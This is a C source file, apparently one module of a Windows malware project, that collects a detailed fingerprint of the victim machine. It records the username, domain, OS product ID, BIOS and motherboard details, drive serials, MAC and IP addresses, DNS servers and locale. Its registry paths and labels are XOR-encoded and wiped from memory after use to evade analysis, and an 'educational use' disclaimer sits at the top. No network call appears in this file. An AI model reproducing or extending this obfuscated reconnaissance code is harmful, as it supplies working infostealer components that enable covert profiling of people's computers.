/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "device_info.h"
#include "strenc.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <iphlpapi.h>
#include <shlobj.h>

static const BYTE di_header[] = { 0xEA, 0x72, 0x91, 0x1D, 0xF5, 0x62, 0xE2, 0x0A, 0xE6, 0x75, 0x91, 0x17, 0xEA, 0x6C, 0x83, 0x0A, 0xE2, 0x1B, 0xEF, 0x78, 0xEC, 0x7E, 0x9B, 0x78, 0xE1, 0x72, 0x8E, 0x1D };
static const BYTE di_sec_os[] = { 0x8A, 0x16, 0xEF, 0x78, 0xE8, 0x6B, 0x87, 0x0A, 0xE6, 0x6F, 0x8B, 0x16, 0xE0, 0x1B, 0x91, 0x01, 0xF4, 0x6F, 0x87, 0x15, 0x87, 0x16, 0xEF, 0x75, 0xAD };
static const BYTE di_sec_hw[] = { 0x8A, 0x16, 0xEF, 0x78, 0xEF, 0x7A, 0x90, 0x1C, 0xF0, 0x7A, 0x90, 0x1D, 0x87, 0x16, 0xEF, 0x75, 0xAD };
static const BYTE di_sec_stor[] = { 0x8A, 0x16, 0xEF, 0x78, 0xF4, 0x6F, 0x8D, 0x0A, 0xE6, 0x7C, 0x87, 0x78, 0x8A, 0x16, 0xEF, 0x52 };
static const BYTE di_sec_net[] = { 0x8A, 0x16, 0xEF, 0x78, 0xE9, 0x7E, 0x96, 0x0F, 0xE8, 0x69, 0x89, 0x78, 0x8A, 0x16, 0xEF, 0x52 };
static const BYTE di_sec_loc[] = { 0x8A, 0x16, 0xEF, 0x78, 0xEB, 0x74, 0x81, 0x19, 0xEB, 0x7E, 0xE2, 0x7E, 0x87, 0x68, 0x9B, 0x0B, 0xF3, 0x7E, 0x8F, 0x78, 0x8A, 0x16, 0xEF, 0x52 };
static const BYTE di_sec_id[] = { 0x8A, 0x16, 0xEF, 0x78, 0xEE, 0x7F, 0x87, 0x16, 0xF3, 0x72, 0x96, 0x01, 0x87, 0x16, 0xEF, 0x75, 0xAD };
static const BYTE di_ntkey[] = { 0xF4, 0x74, 0x84, 0x0C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x76, 0xAB, 0x3B, 0xD5, 0x54, 0xB1, 0x37, 0xC1, 0x4F, 0x9E, 0x0F, 0xCE, 0x55, 0xA6, 0x37, 0xD0, 0x48, 0xE2, 0x16, 0xF3, 0x67, 0x81, 0x2D, 0xD5, 0x49, 0xA7, 0x36, 0xD3, 0x6D, 0xA7, 0x2A, 0xD4, 0x52, 0xAD, 0x36 };
static const BYTE di_cpukey[] = { 0xEF, 0x7A, 0x90, 0x1C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x7F, 0x87, 0x0B, 0xE4, 0x69, 0x8B, 0x08, 0xF3, 0x72, 0x8D, 0x16, 0xFB, 0x68, 0xBB, 0x2B, 0xD3, 0x5E, 0xAF, 0x04, 0xE4, 0x5E, 0xAC, 0x2C, 0xD5, 0x5A, 0xAE, 0x08, 0xD5, 0x54, 0xA1, 0x3D, 0xD4, 0x48, 0xAD, 0x2A, 0xFB, 0x0B };
static const BYTE di_bioskey[] = { 0xEF, 0x7A, 0x90, 0x1C, 0xF0, 0x7A, 0x90, 0x1D, 0xFB, 0x7F, 0x87, 0x0B, 0xE4, 0x69, 0x8B, 0x08, 0xF3, 0x72, 0x8D, 0x16, 0xFB, 0x68, 0xBB, 0x2B, 0xD3, 0x5E, 0xAF, 0x04, 0xE5, 0x72, 0x8D, 0x0B };

#define APPND(fmt, ...) do { \
    int _n = snprintf(p, rem, fmt, ##__VA_ARGS__); \
    if (_n > 0 && (size_t)_n < rem) { p += _n; rem -= (size_t)_n; } \
} while(0)


static void RegStr(HKEY root, const char *subkey, const char *val,
                   char *out, DWORD outSize) {
    HKEY hk;
    if (RegOpenKeyExA(root, subkey, 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        DWORD sz = outSize;
        RegQueryValueExA(hk, val, NULL, NULL, (BYTE *)out, &sz);
        RegCloseKey(hk);
    }
}


static void CollectOSInfo(char *p, size_t rem, char **endp, size_t *endrem) {
    char osName[256]    = "Windows";
    char osBuild[64]    = "?";
    char osVer[64]      = "?";
    char productId[128] = "?";
    char installDate[64]= "?";
    char editionId[128] = "?";

    char ntKey[48]; SeDec(ntKey, di_ntkey, sizeof(di_ntkey));
    RegStr(HKEY_LOCAL_MACHINE, ntKey, "ProductName",     osName,     sizeof(osName));
    RegStr(HKEY_LOCAL_MACHINE, ntKey, "CurrentBuild",    osBuild,    sizeof(osBuild));
    RegStr(HKEY_LOCAL_MACHINE, ntKey, "DisplayVersion",  osVer,      sizeof(osVer));
    RegStr(HKEY_LOCAL_MACHINE, ntKey, "ProductId",       productId,  sizeof(productId));
    RegStr(HKEY_LOCAL_MACHINE, ntKey, "EditionID",       editionId,  sizeof(editionId));

    {
        HKEY hk;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, ntKey, 0, KEY_READ, &hk) == ERROR_SUCCESS) {
            DWORD instTime = 0, sz = sizeof(instTime);
            if (RegQueryValueExA(hk, "InstallDate", NULL, NULL,
                                 (BYTE *)&instTime, &sz) == ERROR_SUCCESS && instTime) {
                time_t t = (time_t)instTime;
                struct tm *tm = gmtime(&t);
                if (tm)
                    snprintf(installDate, sizeof(installDate),
                             "%04d-%02d-%02d", tm->tm_year+1900, tm->tm_mon+1, tm->tm_mday);
            }
            RegCloseKey(hk);
        }
    }
    SecureZeroMemory(ntKey, sizeof(ntKey));

    SYSTEM_INFO si;
    GetSystemInfo(&si);
    const char *arch = "Unknown";
    switch (si.wProcessorArchitecture) {
        case PROCESSOR_ARCHITECTURE_AMD64: arch = "x86_64 (64-bit)"; break;
        case PROCESSOR_ARCHITECTURE_INTEL: arch = "x86 (32-bit)";    break;
        case 12:                           arch = "ARM64";            break;
    }

    { char _s[28]; SeDec(_s, di_sec_os, sizeof(di_sec_os)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }
    APPND(
        "OS Name         : %s\n"
        "Edition         : %s\n"
        "Version         : %s (Build %s)\n"
        "Architecture    : %s\n"
        "Product ID      : %s\n"
        "Install Date    : %s\n"
        "\n",
        osName, editionId, osVer, osBuild, arch, productId, installDate);

    *endp = p; *endrem = rem;
}


static void CollectHardwareInfo(char *p, size_t rem, char **endp, size_t *endrem) {
    char cpuName[256] = "Unknown";
    { char _ck[48]; SeDec(_ck, di_cpukey, sizeof(di_cpukey));
      RegStr(HKEY_LOCAL_MACHINE, _ck, "ProcessorNameString", cpuName, sizeof(cpuName));
      SecureZeroMemory(_ck, sizeof(_ck)); }

    SYSTEM_INFO si;
    GetSystemInfo(&si);

    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);

    int scrW = GetSystemMetrics(SM_CXSCREEN);
    int scrH = GetSystemMetrics(SM_CYSCREEN);
    int monitors = GetSystemMetrics(SM_CMONITORS);

    char biosVendor[256]  = "Unknown";
    char biosVer[256]     = "Unknown";
    char boardMfg[256]    = "Unknown";
    char boardProd[256]   = "Unknown";
    char sysMfg[256]      = "Unknown";
    char sysProd[256]     = "Unknown";
    char sysSKU[256]      = "Unknown";
    char biosDate[128]    = "Unknown";

    char biosKey[36]; SeDec(biosKey, di_bioskey, sizeof(di_bioskey));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "BIOSVendor",             biosVendor, sizeof(biosVendor));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "BIOSVersion",            biosVer,    sizeof(biosVer));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "BIOSReleaseDate",        biosDate,   sizeof(biosDate));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "BaseBoardManufacturer",  boardMfg,   sizeof(boardMfg));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "BaseBoardProduct",       boardProd,  sizeof(boardProd));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "SystemManufacturer",     sysMfg,     sizeof(sysMfg));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "SystemProductName",      sysProd,    sizeof(sysProd));
    RegStr(HKEY_LOCAL_MACHINE, biosKey, "SystemSKU",              sysSKU,     sizeof(sysSKU));
    SecureZeroMemory(biosKey, sizeof(biosKey));

    { char _s[20]; SeDec(_s, di_sec_hw, sizeof(di_sec_hw)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }
    APPND(
        "CPU             : %s\n"
        "Logical Cores   : %lu\n"
        "RAM             : %llu MB (%llu GB)\n"
        "Display         : %dx%d (%d monitor%s)\n"
        "System Mfg      : %s\n"
        "System Model    : %s\n"
        "System SKU      : %s\n"
        "BIOS Vendor     : %s\n"
        "BIOS Version    : %s\n"
        "BIOS Date       : %s\n"
        "Motherboard     : %s %s\n"
        "\n",
        cpuName, (unsigned long)si.dwNumberOfProcessors,
        (unsigned long long)(mem.ullTotalPhys / (1024*1024)),
        (unsigned long long)(mem.ullTotalPhys / (1024ULL*1024*1024)),
        scrW, scrH, monitors, monitors != 1 ? "s" : "",
        sysMfg, sysProd, sysSKU,
        biosVendor, biosVer, biosDate,
        boardMfg, boardProd);

    *endp = p; *endrem = rem;
}


static void CollectDriveInfo(char *p, size_t rem, char **endp, size_t *endrem) {
    { char _s[20]; SeDec(_s, di_sec_stor, sizeof(di_sec_stor)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }

    char drives[256];
    DWORD len = GetLogicalDriveStringsA(sizeof(drives), drives);
    if (len && len < sizeof(drives)) {
        for (char *d = drives; *d; d += strlen(d) + 1) {
            UINT type = GetDriveTypeA(d);
            const char *typeStr;
            switch (type) {
                case DRIVE_FIXED:     typeStr = "Fixed";     break;
                case DRIVE_REMOVABLE: typeStr = "Removable"; break;
                case DRIVE_REMOTE:    typeStr = "Network";   break;
                case DRIVE_CDROM:     typeStr = "CD-ROM";    break;
                case DRIVE_RAMDISK:   typeStr = "RAMDisk";   break;
                default:              typeStr = "Unknown";   break;
            }

            char volName[256]  = "";
            char fsName[64]    = "";
            DWORD serial = 0;
            GetVolumeInformationA(d, volName, sizeof(volName),
                                 &serial, NULL, NULL,
                                 fsName, sizeof(fsName));

            ULARGE_INTEGER totalBytes = {0}, freeBytes = {0};
            GetDiskFreeSpaceExA(d, NULL, &totalBytes, &freeBytes);

            APPND("  %s  %s  %s",  d, typeStr, fsName);

            if (volName[0])
                APPND("  \"%s\"", volName);

            if (serial)
                APPND("  Serial:%08lX", (unsigned long)serial);

            if (totalBytes.QuadPart)
                APPND("  %llu GB total, %llu GB free",
                      (unsigned long long)(totalBytes.QuadPart / (1024ULL*1024*1024)),
                      (unsigned long long)(freeBytes.QuadPart  / (1024ULL*1024*1024)));

            APPND("\n");
        }
    }
    APPND("\n");

    *endp = p; *endrem = rem;
}


static void CollectNetworkInfo(char *p, size_t rem, char **endp, size_t *endrem) {
    { char _s[20]; SeDec(_s, di_sec_net, sizeof(di_sec_net)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }

    char hostName[256] = "Unknown";
    DWORD hostSize = sizeof(hostName);
    GetComputerNameExA(ComputerNameDnsFullyQualified, hostName, &hostSize);
    APPND("Hostname        : %s\n", hostName);

    ULONG bufLen = sizeof(IP_ADAPTER_INFO) * 16;
    IP_ADAPTER_INFO *info = (IP_ADAPTER_INFO *)malloc(bufLen);
    if (info) {
        if (GetAdaptersInfo(info, &bufLen) == ERROR_BUFFER_OVERFLOW) {
            free(info);
            info = (IP_ADAPTER_INFO *)malloc(bufLen);
        }
        if (info && GetAdaptersInfo(info, &bufLen) == ERROR_SUCCESS) {
            for (IP_ADAPTER_INFO *a = info; a; a = a->Next) {
                if (a->AddressLength < 6) continue;
                APPND("  Adapter        : %s\n", a->Description);
                APPND("    MAC          : %02X:%02X:%02X:%02X:%02X:%02X\n",
                      a->Address[0], a->Address[1], a->Address[2],
                      a->Address[3], a->Address[4], a->Address[5]);
                APPND("    IP           : %s\n", a->IpAddressList.IpAddress.String);
                APPND("    Subnet       : %s\n", a->IpAddressList.IpMask.String);
                APPND("    Gateway      : %s\n", a->GatewayList.IpAddress.String);
                APPND("    DHCP         : %s\n", a->DhcpEnabled ? "Yes" : "No");
                if (a->DhcpEnabled)
                    APPND("    DHCP Server  : %s\n", a->DhcpServer.IpAddress.String);
            }
        }
        free(info);
    }

    {
        ULONG fLen = sizeof(FIXED_INFO);
        FIXED_INFO *fi = (FIXED_INFO *)malloc(fLen);
        if (fi) {
            if (GetNetworkParams(fi, &fLen) == ERROR_BUFFER_OVERFLOW) {
                free(fi);
                fi = (FIXED_INFO *)malloc(fLen);
            }
            if (fi && GetNetworkParams(fi, &fLen) == ERROR_SUCCESS) {
                APPND("DNS Server      : %s\n", fi->DnsServerList.IpAddress.String);
                for (IP_ADDR_STRING *dns = fi->DnsServerList.Next; dns; dns = dns->Next)
                    APPND("DNS Server      : %s\n", dns->IpAddress.String);
                APPND("Domain Name     : %s\n", fi->DomainName);
            }
            free(fi);
        }
    }

    APPND("\n");
    *endp = p; *endrem = rem;
}


static void CollectLocaleInfo(char *p, size_t rem, char **endp, size_t *endrem) {
    char lang[128]    = "Unknown";
    char country[128] = "Unknown";
    GetLocaleInfoA(LOCALE_SYSTEM_DEFAULT, LOCALE_SENGLANGUAGE,  lang,    sizeof(lang));
    GetLocaleInfoA(LOCALE_SYSTEM_DEFAULT, LOCALE_SENGCOUNTRY,   country, sizeof(country));

    TIME_ZONE_INFORMATION tz;
    GetTimeZoneInformation(&tz);
    char tzName[128] = "Unknown";
    WideCharToMultiByte(CP_UTF8, 0, tz.StandardName, -1, tzName, sizeof(tzName), NULL, NULL);

    ULONGLONG uptimeMs = GetTickCount64();
    DWORD totalSec = (DWORD)(uptimeMs / 1000);
    DWORD days  = totalSec / 86400;
    DWORD hours = (totalSec % 86400) / 3600;
    DWORD mins  = (totalSec % 3600) / 60;

    { char _s[28]; SeDec(_s, di_sec_loc, sizeof(di_sec_loc)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }
    APPND(
        "Language        : %s (%s)\n"
        "Timezone        : %s (UTC%+d)\n"
        "System Uptime   : %lu days %02lu:%02lu\n"
        "\n",
        lang, country,
        tzName, (int)(-tz.Bias / 60),
        (unsigned long)days, (unsigned long)hours, (unsigned long)mins);

    *endp = p; *endrem = rem;
}


void CollectDeviceFingerprint(char *outBuf, size_t bufSize) {
    char *p = outBuf;
    size_t rem = bufSize;

    char compName[256] = "Unknown";
    DWORD compSize = sizeof(compName);
    GetComputerNameA(compName, &compSize);

    char userName[256] = "Unknown";
    DWORD userSize = sizeof(userName);
    GetUserNameA(userName, &userSize);

    char domainName[256] = "";
    DWORD domainSize = sizeof(domainName);
    GetComputerNameExA(ComputerNameDnsDomain, domainName, &domainSize);
    if (domainName[0] == '\0') strcpy(domainName, "WORKGROUP");

    SYSTEMTIME st;
    GetLocalTime(&st);

    {
        char _sep[50];
        memset(_sep, '=', 48);
        _sep[48] = '\n';
        _sep[49] = '\0';
        char _hdr[32];
        SeDec(_hdr, di_header, sizeof(di_header));
        APPND("%s          %s\n%s", _sep, _hdr, _sep);
        SecureZeroMemory(_hdr, sizeof(_hdr));
        SecureZeroMemory(_sep, sizeof(_sep));
    }
    APPND(
        "Generated       : %04d-%02d-%02d %02d:%02d:%02d\n"
        "\n",
        st.wYear, st.wMonth, st.wDay,
        st.wHour, st.wMinute, st.wSecond);
    { char _s[20]; SeDec(_s, di_sec_id, sizeof(di_sec_id)); APPND("%s", _s); SecureZeroMemory(_s, sizeof(_s)); }
    APPND(
        "Computer Name   : %s\n"
        "Username        : %s\n"
        "Domain          : %s\n"
        "\n",
        compName, userName, domainName);

    CollectOSInfo(p, rem, &p, &rem);
    CollectHardwareInfo(p, rem, &p, &rem);
    CollectDriveInfo(p, rem, &p, &rem);
    CollectNetworkInfo(p, rem, &p, &rem);
    CollectLocaleInfo(p, rem, &p, &rem);
}
